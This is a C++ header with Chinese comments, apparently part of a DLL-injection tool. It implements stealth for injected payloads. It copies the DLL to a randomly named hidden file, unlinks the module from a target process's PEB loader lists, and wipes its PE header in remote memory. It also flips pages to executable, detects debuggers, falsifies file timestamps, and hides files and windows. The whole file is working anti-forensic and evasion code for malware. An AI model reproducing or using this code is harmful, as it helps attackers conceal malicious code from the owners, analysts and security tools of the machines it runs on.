// Cloak.h - 混淆 / 隐藏 / 抹除特征（C++ 版）
#pragma once

#include "../common.h"
#include <random>
#include <cstdio>

namespace receipt {

// x64 PEB 布局
constexpr uint32_t PEB_LDR_OFFSET = 0x18;
constexpr uint32_t LDR_INLOADORDER_OFFSET = 0x10;
constexpr uint32_t LDR_INMEMORYORDER_OFFSET = 0x20;
constexpr uint32_t LDR_INITORDER_OFFSET = 0x30;
constexpr uint32_t ENTRY_DLLBASE = 0x30;

class Cloak {
public:
    // 随机化载荷：复制到随机名文件
    static std::wstring RandomizePayload(const std::wstring& dllPath) {
        std::wstring dir = dllPath;
        std::wstring ext;
        size_t pos = dir.find_last_of(L"\\/");
        if (pos != std::wstring::npos) {
            dir = dir.substr(0, pos);
            ext = dllPath.substr(dllPath.find_last_of(L'.'));
        }

        std::random_device rd;
        std::mt19937 gen(rd());
        const wchar_t* chars = L"abcdef0123456789";
        std::wstring name = L"r_";
        for (int i = 0; i < 12; i++) name += chars[gen() % 16];
        name += ext;
        std::wstring newPath = dir + L"\\" + name;

        if (CopyFileW(dllPath.c_str(), newPath.c_str(), FALSE)) {
            SetFileAttributesW(newPath.c_str(), FILE_ATTRIBUTE_HIDDEN);
            return newPath;
        }
        return dllPath;  // 失败用原路径
    }

    // PEB 摘链
    static bool UnlinkFromPeb(uint32_t pid, uint64_t moduleBase) {
        HANDLE hProc = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ | PROCESS_VM_WRITE | PROCESS_VM_OPERATION, FALSE, pid);
        if (!hProc) return false;

        uint64_t peb = 0;
        using NtQueryInformationProcessFn = NTSTATUS(NTAPI*)(HANDLE, int, PVOID, ULONG, PULONG);
        auto ntQueryInfo = reinterpret_cast<NtQueryInformationProcessFn>(Resolve(L"ntdll.dll", "NtQueryInformationProcess"));
        if (!ntQueryInfo) { CloseHandle(hProc); return false; }

        // 使用系统定义的 PROCESS_BASIC_INFORMATION（winternl.h），避免手写结构体对齐错误
        PROCESS_BASIC_INFORMATION pbi{};
        NTSTATUS status = ntQueryInfo(hProc, 0 /* ProcessBasicInformation */, &pbi, sizeof(pbi), nullptr);
        if (status != 0 || pbi.PebBaseAddress == nullptr) { CloseHandle(hProc); return false; }
        peb = reinterpret_cast<uint64_t>(pbi.PebBaseAddress);

        uint64_t ldr = ReadUInt64(hProc, peb + PEB_LDR_OFFSET);
        if (ldr == 0) { CloseHandle(hProc); return false; }

        UnlinkList(hProc, ldr + LDR_INLOADORDER_OFFSET, 0x00, moduleBase);
        UnlinkList(hProc, ldr + LDR_INMEMORYORDER_OFFSET, 0x10, moduleBase);
        UnlinkList(hProc, ldr + LDR_INITORDER_OFFSET, 0x20, moduleBase);
        CloseHandle(hProc);
        return true;
    }

    // 抹除 PE 头
    static bool ErasePeHeader(uint32_t pid, uint64_t moduleBase) {
        HANDLE hProc = OpenProcess(PROCESS_VM_READ | PROCESS_VM_WRITE | PROCESS_VM_OPERATION, FALSE, pid);
        if (!hProc) return false;
        uint8_t zeros[0x1000] = {0};
        SIZE_T written = 0;
        bool ok = WriteProcessMemory(hProc, reinterpret_cast<void*>(moduleBase), zeros, 0x1000, &written) != FALSE;
        CloseHandle(hProc);
        return ok;
    }

    // W→X 权限翻转
    static bool FlipToExecuteRead(uint32_t pid, uint64_t addr, uint32_t size) {
        HANDLE hProc = OpenProcess(PROCESS_VM_OPERATION, FALSE, pid);
        if (!hProc) return false;
        DWORD old = 0;
        bool ok = VirtualProtectEx(hProc, reinterpret_cast<void*>(addr), size, PAGE_EXECUTE_READ, &old) != FALSE;
        CloseHandle(hProc);
        return ok;
    }

    static bool FlipLocalToExecuteRead(void* addr, uint32_t size) {
        DWORD old = 0;
        return VirtualProtect(addr, size, PAGE_EXECUTE_READ, &old) != FALSE;
    }

    // 反调试
    static bool IsDebugged(uint32_t pid) {
        if (IsDebuggerPresent()) return true;
        HANDLE hProc = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
        if (hProc) {
            BOOL remote = FALSE;
            CheckRemoteDebuggerPresent(hProc, &remote);
            CloseHandle(hProc);
            if (remote) return true;
        }
        return false;
    }

    // 时间戳抹除：随机化到 2010~2020
    static bool RandomizeTimestamp(const std::wstring& path) {
        std::random_device rd;
        std::mt19937 gen(rd());
        std::uniform_int_distribution<> days(0, 3650);

        // 2010-01-01 00:00:00 的 FILETIME
        SYSTEMTIME st{};
        st.wYear = 2010; st.wMonth = 1; st.wDay = 1;
        FILETIME base;
        SystemTimeToFileTime(&st, &base);

        ULARGE_INTEGER ul;
        ul.LowPart = base.dwLowDateTime;
        ul.HighPart = base.dwHighDateTime;
        ul.QuadPart += static_cast<uint64_t>(days(gen)) * 86400ULL * 10000000ULL;

        FILETIME ft;
        ft.dwLowDateTime = ul.LowPart;
        ft.dwHighDateTime = ul.HighPart;

        HANDLE h = CreateFileW(path.c_str(), FILE_WRITE_ATTRIBUTES, FILE_SHARE_READ | FILE_SHARE_WRITE,
            nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (h == INVALID_HANDLE_VALUE) return false;
        SetFileTime(h, &ft, &ft, &ft);
        CloseHandle(h);
        return true;
    }

    // 文件隐藏（Hidden + System）
    static bool HideFile(const std::wstring& path) {
        DWORD attr = GetFileAttributesW(path.c_str());
        if (attr == INVALID_FILE_ATTRIBUTES) return false;
        return SetFileAttributesW(path.c_str(), attr | FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM) != FALSE;
    }

    // 隐藏窗口
    static bool HideWindow(uint32_t pid) {
        HWND hwnd = FindMainWindow(pid);
        if (hwnd) {
            ShowWindow(hwnd, SW_HIDE);
            return true;
        }
        return false;
    }

private:
    static uint64_t ReadUInt64(HANDLE hProc, uint64_t addr) {
        uint64_t buf = 0;
        SIZE_T read = 0;
        if (ReadProcessMemory(hProc, reinterpret_cast<void*>(addr), &buf, 8, &read) && read == 8)
            return buf;
        return 0;
    }

    static bool WriteUInt64(HANDLE hProc, uint64_t addr, uint64_t value) {
        SIZE_T written = 0;
        return WriteProcessMemory(hProc, reinterpret_cast<void*>(addr), &value, 8, &written) != FALSE;
    }

    static void UnlinkList(HANDLE hProc, uint64_t listHeadAddr, uint32_t linksOffset, uint64_t moduleBase) {
        uint64_t head = listHeadAddr;
        uint64_t current = ReadUInt64(hProc, head);

        int guard = 0;
        while (current != 0 && current != head && guard++ < 4096) {
            uint64_t nodeBase = current - linksOffset;
            uint64_t dllBase = ReadUInt64(hProc, nodeBase + ENTRY_DLLBASE);

            if (dllBase == moduleBase) {
                uint64_t flink = ReadUInt64(hProc, current);
                uint64_t blink = ReadUInt64(hProc, current + 8);

                if (blink != 0) WriteUInt64(hProc, blink, flink);
                if (flink != 0) WriteUInt64(hProc, flink + 8, blink);

                WriteUInt64(hProc, current, current);
                WriteUInt64(hProc, current + 8, current);
                return;
            }
            current = ReadUInt64(hProc, current);
        }
    }

    static HWND FindMainWindow(uint32_t pid) {
        struct Ctx { uint32_t pid; HWND hwnd; };
        Ctx ctx{pid, nullptr};
        EnumWindows([](HWND h, LPARAM l) -> BOOL {
            auto* c = reinterpret_cast<Ctx*>(l);
            DWORD p = 0;
            GetWindowThreadProcessId(h, &p);
            if (p == c->pid && IsWindowVisible(h)) {
                c->hwnd = h;
                return FALSE;
            }
            return TRUE;
        }, reinterpret_cast<LPARAM>(&ctx));
        return ctx.hwnd;
    }
};

} // namespace receipt
